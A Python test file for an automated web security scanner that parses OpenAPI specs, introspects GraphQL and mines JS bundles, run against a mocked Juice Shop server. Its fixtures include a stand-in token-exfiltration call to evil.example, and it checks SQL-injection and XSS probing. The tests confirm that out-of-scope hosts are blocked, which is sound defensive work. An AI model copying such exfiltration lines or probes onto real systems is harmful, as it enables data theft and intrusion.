"""OpenAPI import, GraphQL review, and JS route discovery. Scripted origin, no network, no model key."""
import json
import os
from pathlib import Path
from tempfile import TemporaryDirectory
from urllib.parse import parse_qs, urlsplit
import unittest

import httpx

import lab
from app.exchange import Client
from app.governor import Governor
from app.ledger import Ledger
from app.pipeline import run_pipeline
from app.surface import import_spec_source, parse_js, spec_operations
from app.worker_config import TARGET
from app.workers import execute
from tests.fakes import MemoryStore


def quiet(requests=400):
    return Governor(8, requests, 20000, 0, monotonic_fn=lambda: 0, sleep_fn=lambda _seconds: None)


OPENAPI_V3 = {
    "openapi": "3.0.0",
    "servers": [
        {"url": TARGET.rstrip("/")},
        {"url": "http://evil.example"},
    ],
    "paths": {
        "/api/search": {
            "get": {
                "parameters": [{"name": "q", "in": "query", "schema": {"type": "string"}}],
            }
        },
        "/private": {
            "get": {
                "parameters": [{"name": "q", "in": "query", "schema": {"type": "string"}}],
            }
        },
        "/users/{id}": {
            "get": {
                "parameters": [{"name": "id", "in": "path", "schema": {"type": "string"}}],
            }
        },
    },
}

OPENAPI_V2 = {
    "swagger": "2.0",
    "host": "juice-shop:3000",
    "basePath": "/",
    "schemes": ["http"],
    "paths": {
        "/api/search": {
            "get": {
                "parameters": [{"name": "q", "in": "query", "type": "string"}],
            }
        }
    },
}

GRAPHQL_SCHEMA = {
    "data": {
        "__schema": {
            "queryType": {"name": "Query"},
            "mutationType": None,
            "types": [
                {"kind": "OBJECT", "name": "Query", "fields": [
                    {"name": "users", "args": [],
                     "type": {"name": "User", "kind": "OBJECT", "ofType": None}},
                    {"name": "secretKey", "args": [],
                     "type": {"name": "String", "kind": "SCALAR", "ofType": None}},
                ]},
                {"kind": "OBJECT", "name": "User", "fields": [
                    {"name": "email", "args": [],
                     "type": {"name": "String", "kind": "SCALAR", "ofType": None}},
                    {"name": "password", "args": [],
                     "type": {"name": "String", "kind": "SCALAR", "ofType": None}},
                ]},
            ],
        }
    }
}

BUNDLE = """
const table = [{ path: '/admin/settings' }];
fetch('/api/search?q=1');
fetch('/api/orders?id=1');
axios.get('/rest/products');
xhr.open('GET', '/api/users');
fetch('http://evil.example/steal?token=1');
"""


class ApiOrigin:
    """In-scope API, GraphQL, and a same-origin JS bundle. Out-of-origin URLs must never be hit."""

    def __init__(self, store, spec=None):
        self.store = store
        self.urls = []
        self.spec = spec if spec is not None else OPENAPI_V3
        self.methods = []

    def transport(self):
        return httpx.MockTransport(self.handle)

    def handle(self, request):
        url = str(request.url)
        self.urls.append(url)
        self.methods.append(request.method.upper())
        parts = urlsplit(url)
        path = "/" if parts.path in {"", "/"} else parts.path
        query = parse_qs(parts.query)
        if parts.hostname and parts.hostname.lower() not in {"juice-shop", "localhost", "127.0.0.1"}:
            raise AssertionError("out-of-origin request " + url)
        if path == "/openapi.json":
            return self._send(200, json.dumps(self.spec), "application/json")
        if path == "/app.js":
            return self._send(200, BUNDLE, "application/javascript")
        if path == "/graphql":
            try:
                payload = json.loads(request.content.decode() or "{}")
            except json.JSONDecodeError:
                payload = {}
            query_text = str(payload.get("query") or "")
            if "__schema" in query_text:
                return self._send(200, json.dumps(GRAPHQL_SCHEMA), "application/json")
            if "secretKey" in query_text:
                return self._send(200, json.dumps({"data": {"secretKey": "prod-secret-value"}}), "application/json")
            if "password" in query_text or "users" in query_text:
                body = {"data": {"users": [{"email": "ada@example.test", "password": "lab-pass"}]}}
                return self._send(200, json.dumps(body), "application/json")
            return self._send(200, json.dumps({"data": None}), "application/json")
        if path == "/api/search":
            value = query.get("q", [""])[0]
            if value.endswith("'"):
                return self._send(500, "sqlite syntax error near quote", "text/plain")
            if "charterxss" in value:
                return self._send(200, f"<html>result {value}</html>", "text/html")
            return self._send(200, "search ok", "text/plain")
        if path in {"/api/orders", "/rest/products", "/api/users", "/admin/settings", "/users/1"}:
            return self._send(200, json.dumps({"ok": True}), "application/json")
        if path == "/":
            page = '<html><script src="/app.js"></script><a href="/api/search?q=1">search</a></html>'
            return self._send(200, page, "text/html")
        return self._send(404, "missing", "text/plain")

    def _send(self, status, body, content_type="application/json"):
        from uuid import uuid4
        run_id = str(uuid4())
        self.store.add_run(run_id, {"response": {"status": status, "body": body}})
        return httpx.Response(status, content=body.encode(), headers={
            "Content-Type": content_type, "X-Charter-Run": run_id,
        })


class ApiCoverageTests(unittest.TestCase):
    def setUp(self):
        temp = TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.folder = Path(temp.name)
        lab.approve(self.folder, "test-fixture")
        self.store = MemoryStore()
        self.origin = ApiOrigin(self.store)
        self.client = Client(root=self.folder / "approved",
                             charter={"allow": [TARGET], "deny": [TARGET + "private"]},
                             store=self.store, governor=quiet(), transport=self.origin.transport(),
                             campaign_id="campaign", target=TARGET)
        self.client.ledger = Ledger()
        self.spec_path = self.folder / "openapi.json"
        self.spec_path.write_text(json.dumps(OPENAPI_V3), encoding="utf-8")
        self.addCleanup(self._restore_env)
        self._previous_spec = os.environ.get("CHARTER_OPENAPI_SPEC")

    def _restore_env(self):
        if self._previous_spec is None:
            os.environ.pop("CHARTER_OPENAPI_SPEC", None)
        else:
            os.environ["CHARTER_OPENAPI_SPEC"] = self._previous_spec

    def test_openapi_v2_and_v3_parse_paths_and_parameters(self):
        v3 = spec_operations(OPENAPI_V3, TARGET.rstrip("/"))
        paths = {item["path"] for item in v3}
        self.assertIn("/api/search", paths)
        self.assertIn("/private", paths)
        self.assertIn("/users/1", paths)
        search = next(item for item in v3 if item["path"] == "/api/search" and "juice-shop" in item["url"])
        self.assertIn("q", search["params"])
        self.assertIn("q=", search["url"])
        v2 = spec_operations(OPENAPI_V2, TARGET.rstrip("/"))
        self.assertTrue(any(item["path"] == "/api/search" and "q" in item["params"] for item in v2))

    def test_openapi_spec_flows_through_the_gate_and_matrix_and_refuses_out_of_scope(self):
        os.environ["CHARTER_OPENAPI_SPEC"] = str(self.spec_path)
        admitted = import_spec_source(self.client, str(self.spec_path), [], [])
        self.assertGreaterEqual(admitted, 1)
        paths = {row["path"] for row in self.client.ledger.endpoints.values()}
        self.assertIn("/api/search", paths)
        self.assertNotIn("/private", paths)
        self.assertTrue(any("private" in url for _cid, url, _reason, _intent in self.store.blocks))
        self.assertTrue(any("evil.example" in url for _cid, url, _reason, _intent in self.store.blocks))
        self.assertFalse(any("evil.example" in url for url in self.origin.urls))
        self.assertFalse(any(urlsplit(url).path.rstrip("/").endswith("/private") for url in self.origin.urls))
        result = run_pipeline(self.client)
        proven = [item for item in result.findings if item.get("proven") and item.get("check") == "sqli"]
        self.assertTrue(any(item.get("endpoint") == "/api/search" and item.get("run_id") for item in proven),
                        result.observation)
        self.assertTrue(self.client.ledger.attempted("/api/search", "sqli"))
        self.assertFalse(any("evil.example" in url for url in self.origin.urls))

    def test_openapi_url_is_fetched_through_the_charter_client(self):
        admitted = import_spec_source(self.client, TARGET + "openapi.json", [], [])
        self.assertGreaterEqual(admitted, 1)
        self.assertTrue(any(url.rstrip("/").endswith("/openapi.json") for url in self.origin.urls))
        self.assertIn("/api/search", {row["path"] for row in self.client.ledger.endpoints.values()})
        self.assertFalse(any("evil.example" in url for url in self.origin.urls))

    def test_graphql_introspection_binds_a_sensitive_field_finding_to_evidence(self):
        result = execute({"worker": "coverage", "check": "graphql", "intent": "review schema",
                          "url": TARGET + "graphql"}, self.client)
        introspected = [item for item in result.findings
                        if item.get("check") == "graphql" and item.get("proven")
                        and "introspection" in item.get("title", "").lower()]
        sensitive = [item for item in result.findings
                     if item.get("check") == "graphql" and item.get("proven")
                     and ("sensitive" in item.get("title", "").lower()
                          or "excessive" in item.get("title", "").lower())]
        self.assertTrue(introspected and introspected[0].get("run_id"), result.observation)
        self.assertTrue(sensitive and sensitive[0].get("run_id"), result.observation)
        self.assertEqual(sensitive[0].get("endpoint"), "/graphql")
        self.assertIn("types=", result.observation)
        self.assertNotIn("prod-secret-value", result.observation)
        self.assertNotIn("lab-pass", result.observation)
        self.assertTrue(any("/graphql" in url for url in self.origin.urls))
        self.assertTrue(self.client.ledger.attempted("/graphql", "graphql"))

    def test_js_bundle_extracts_routes_and_records_out_of_origin_without_requesting_them(self):
        parsed = parse_js(BUNDLE, TARGET)
        same_paths = {urlsplit(item["url"]).path for item in parsed["same"]}
        self.assertIn("/api/orders", same_paths)
        self.assertIn("/rest/products", same_paths)
        self.assertTrue(any("id" in item["params"] for item in parsed["same"] if "/api/orders" in item["url"]))
        self.assertTrue(any("evil.example" in item["url"] for item in parsed["foreign"]))
        execute({"worker": "recon", "intent": "map scripts"}, self.client)
        paths = {row["path"] for row in self.client.ledger.endpoints.values()}
        self.assertIn("/api/orders", paths)
        self.assertTrue(any(row["path"] == "/api/orders" and "id" in row["params"]
                            for row in self.client.ledger.endpoints.values()))
        self.assertTrue(any("evil.example" in item["url"] for item in self.client.ledger.foreign))
        self.assertFalse(any("evil.example" in url for url in self.origin.urls))
        self.assertGreaterEqual(self.client.ledger.snapshot()["out_of_origin"], 1)

    def test_endpoint_check_dedup_holds_across_openapi_and_js_routes(self):
        os.environ["CHARTER_OPENAPI_SPEC"] = str(self.spec_path)
        execute({"worker": "recon", "intent": "map scripts"}, self.client)
        import_spec_source(self.client, str(self.spec_path), [], [])
        search_rows = [row for row in self.client.ledger.endpoints.values() if row["path"] == "/api/search"]
        self.assertEqual(len(search_rows), 1)
        self.assertIn("q", search_rows[0]["params"])
        result = run_pipeline(self.client)
        probes = [url for url in self.origin.urls if "/api/search" in url and "charterbase" in url]
        self.assertEqual(len(probes), 2, probes)
        self.assertEqual(self.client.ledger.attempts.get(("/api/search", "sqli")), "proven")
        xss = [url for url in self.origin.urls if "/api/search" in url and "charterxss" in url]
        self.assertEqual(len(xss), 1, xss)
        self.assertTrue(any(item.get("check") == "sqli" and item.get("proven") for item in result.findings))
        self.assertFalse(any("evil.example" in url for url in self.origin.urls))
        run_pipeline(self.client)
        self.assertEqual(len([url for url in self.origin.urls if "/api/search" in url and "charterbase" in url]), 2)


if __name__ == "__main__":
    unittest.main()
